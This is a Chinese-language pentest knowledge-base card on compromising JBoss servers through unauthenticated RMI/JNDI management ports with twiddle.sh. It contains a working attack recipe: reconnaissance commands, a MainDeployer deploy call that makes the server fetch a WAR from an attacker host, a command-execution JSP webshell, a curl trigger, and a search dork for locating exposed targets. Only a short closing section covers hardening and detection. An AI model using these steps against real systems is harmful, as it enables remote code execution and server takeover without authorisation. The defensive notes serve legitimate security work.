---
id: web-java-component-jboss-twiddle-rmi-jmx-maindeployer-war-deploy
title: JBoss 未授权 RMI/JNDI 调 MBean（twiddle.sh）：get jboss.system:type=ServerInfo 信息收集 + invoke jboss.system:service=MainDeployer deploy 部署远程 WAR 拿 webshell
type: scenario
domain: web
path: web/java/component
technique: jboss-twiddle-rmi-jmx-maindeployer-war-deploy
tags:
- java
- jboss
- jmx
- rmi
- jndi
- twiddle
- war-deploy
- webshell
- initial-access
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1536
  verified_at: '2026-12-22T14:51:41+08:00'
  notes: 已对照原文及关键截图核对；twiddle 命令与端口(4444/1098/1099)与原文一致；已删除原文未支持的版本泛化表述
url: /docs/web/java/component/web-java-component-jboss-twiddle-rmi-jmx-maindeployer-war-deploy/
draft: false
kb_aliases:
- JBoss RMI 未授权 MBean 调用
- twiddle.sh invoke MainDeployer deploy
- twiddle.bat 调用 MBean
- JBoss 4444 1098 1099
- JBoss ServerInfo 信息泄露
- jboss.system:service=MainDeployer
- JBoss RMI 部署 war
- JBoss 远程方法调用 部署 webshell
---

## 一句话结论

当 JBoss 的 jmx-console 加了密码或不可用时，只要其 RMI/JNDI 端口（原文：RMI 默认 4444，JNDI 1098/1099）可达且未要求认证，就能用 JBoss 自带的 `twiddle.sh`（Windows 为 `twiddle.bat`）经 RMI 直接调用 MBean：`get jboss.system:type=ServerInfo` 读主机/Java 信息，`invoke jboss.system:service=MainDeployer deploy <war URL>` 让服务器下载并部署恶意 WAR，随后访问 WAR 里的 JSP webshell 执行命令。

## 原理

- **JMX 管理面不只有 jmx-console**：JBoss 的 MBean 服务器可通过多种协议访问；jmx-console 只是 HTTP 的 HtmlAdaptor 入口，RMI/JNDI 是客户端程序与服务器互调的另一条通道。原文指出"通常 JMX 控制台保护方法是加一个密码保护，然而这不是访问 JBoss 应用服务器组件的唯一方式"。
- **twiddle 是 JBoss 自带客户端**：`twiddle.sh`（`bin/` 下，Windows 为 `twiddle.bat`）通过 JNDI URL（`-s, --server=<url>`）连接远程 JBoss，读取/修改 MBean 属性并调用方法，等价于 JMX 控制台的 invoke 功能；原文示例命令没有带 `-u/-p`，说明该 RMI/JNDI 接口在示例环境中无需认证即可调用（是否要求认证取决于目标配置）。
- **MainDeployer 是部署入口**：`org.jboss.deployment.MainDeployer.deploy(String urlspec)` 接收 URL 形式的部署路径，下载后交给相应 SubDeployer 安装；调用 `jboss.system:service=MainDeployer` 的 `deploy` 并传入 `http://<攻击者>/shell.war`，服务器就会抓取 WAR 并热部署。
- **WAR 里的 webshell**：WAR 含 `WEB-INF/web.xml` 与 JSP（`Runtime.getRuntime().exec(request.getParameter("cmd"))`，结果写回响应），部署后的上下文路径即 WAR 名（如 `/shell/shell.jsp?cmd=ls`）。
- **端口**：原文给出 RMI 接口默认在 4444，JNDI 接口默认开启在 1098 和 1099。
- **为什么成立**：twiddle 与 jmx-console 操作的是同一个 MBeanServer；未授权的 RMI/JNDI 通道把"管理接口"直接暴露给能连到这些端口的任何人，而 MainDeployer.deploy 本身就是为热部署设计的合法能力，因此无需任何漏洞即可部署任意 WAR。

## 触发条件

- 目标为 JBoss AS（原文环境 4.2.3.GA）。
- RMI/JNDI 端口（4444、1098、1099）从攻击者可达，且未启用认证（或已知凭据）。
- JBoss 服务器能访问攻击者提供的 WAR URL（出站可达；若被防火墙阻断，改用 BSHDeployer 本地落盘，见关联卡）。
- 已构造含 JSP webshell 的 WAR。

## 利用步骤

1. 用 `twiddle.sh` 测试连通并读 MBean：`./twiddle.sh -s <host> get jboss.system:type=ServerInfo`，返回 ActiveThreadCount、OSArch、OSName、OSVersion、HostName、HostAddress、JavaVersion 等。
2. 构造 WAR：`jar cvf shell.war WEB-INF shell.jsp`（`WEB-INF/web.xml` 把 `/shell.jsp` 映射为 servlet；JSP 执行 `cmd` 参数命令并输出）。
3. 调用部署：`./twiddle.sh -s <host> invoke jboss.system:service=MainDeployer deploy http://<attacker>/shell.war`。
4. 访问 `http://<host>:8080/shell/shell.jsp?cmd=ls` 执行命令。

## PoC

```bash
# 1) 信息收集（RMI/JNDI 通道，无需 jmx-console 账号）
./twiddle.sh -s <jboss-host> get jboss.system:type=ServerInfo
# 输出示例：ActiveThreadCount=50 AvailableProcessors=1 OSArch=amd64 ... OSName=Linux
#           HostName=<host> HostAddress=127.0.1.1 JavaVersion=1.6.0_06 ...

# 2) 远程部署 WAR（JBoss 需能访问该 URL）
./twiddle.sh -s <jboss-host> invoke jboss.system:service=MainDeployer deploy http://<attacker>/shell.war

# 3) 访问 webshell
curl "http://<jboss-host>:8080/shell/shell.jsp?cmd=id"
```

```text
shell.war
├── META-INF/MANIFEST.MF        (jar 自动生成)
├── WEB-INF/web.xml             (把 /shell.jsp 映射为 servlet)
└── shell.jsp                   (Runtime.getRuntime().exec(request.getParameter("cmd")))

jar cvf shell.war WEB-INF shell.jsp
```

## 变体与关联

- 变体：同一 MBean 也可在未授权 jmx-console 的 HtmlAdaptor 页面里 invoke（见 [[web-java-component-jboss-jmx-console-addurl-war-deploy-rce]]），或用 DeploymentScanner 的 `addURL`；twiddle 走的是 RMI/JNDI 通道，不受 jmx-console 密码保护影响。
- 变体：除 ServerInfo 外还可读其他 MBean 属性；`jboss.system:type=Server` 的 `shutdown()` 可关闭服务（属拒绝服务，不展开）。
- 变体：JBoss 服务器出站被防火墙阻断时，改用 BSHDeployer 把 WAR 写到本地再 `deploy file:/...`，见 [[web-java-component-jboss-bshdeployer-beanshell-local-war-deploy]]。
- 关联：[[web-java-component-jboss-web-console-invoker-jmxinvokerservlet-mbean-invoke]]（HTTP 侧 Invoker 端点）、[[web-java-component-jboss-jexboss-jmxinvokerservlet-deserialization]]（JMXInvokerServlet 反序列化）、[[web-java-component-jboss-remoting-serverinvocationhandler-rpc-echo]]（4446 remoting 反序列化）。
- 边界：现代 JBoss/WildFly 默认启用 JMX 认证并移除旧式 RMI 接口；目标若禁用 4444/1098/1099 或开启认证则不成立；twiddle 版本与目标 JBoss 大版本需大致匹配。
- 探测：`inurl:"jmx-console/HtmlAdaptor" intitle:"Welcome to JBoss"` 可找暴露 jmx-console 的 JBoss。

## 检测与防御

- 加固：为 JMX 接口启用认证与 TLS，绑定到管理网段；不需要远程管理时关闭 4444/1098/1099 与 jmx-console/web-console。
- 检测：4444/1098/1099 的非管理来源连接；JMX 审计中 MainDeployer.deploy 的异常 URL；webapps 下出现非预期 WAR/JSP。
- 检测（文件侧）：`server/default/deploy` 与 `server/default/work` 出现新部署的 war 目录；WAR 内含调用 `Runtime.exec` 的 JSP。
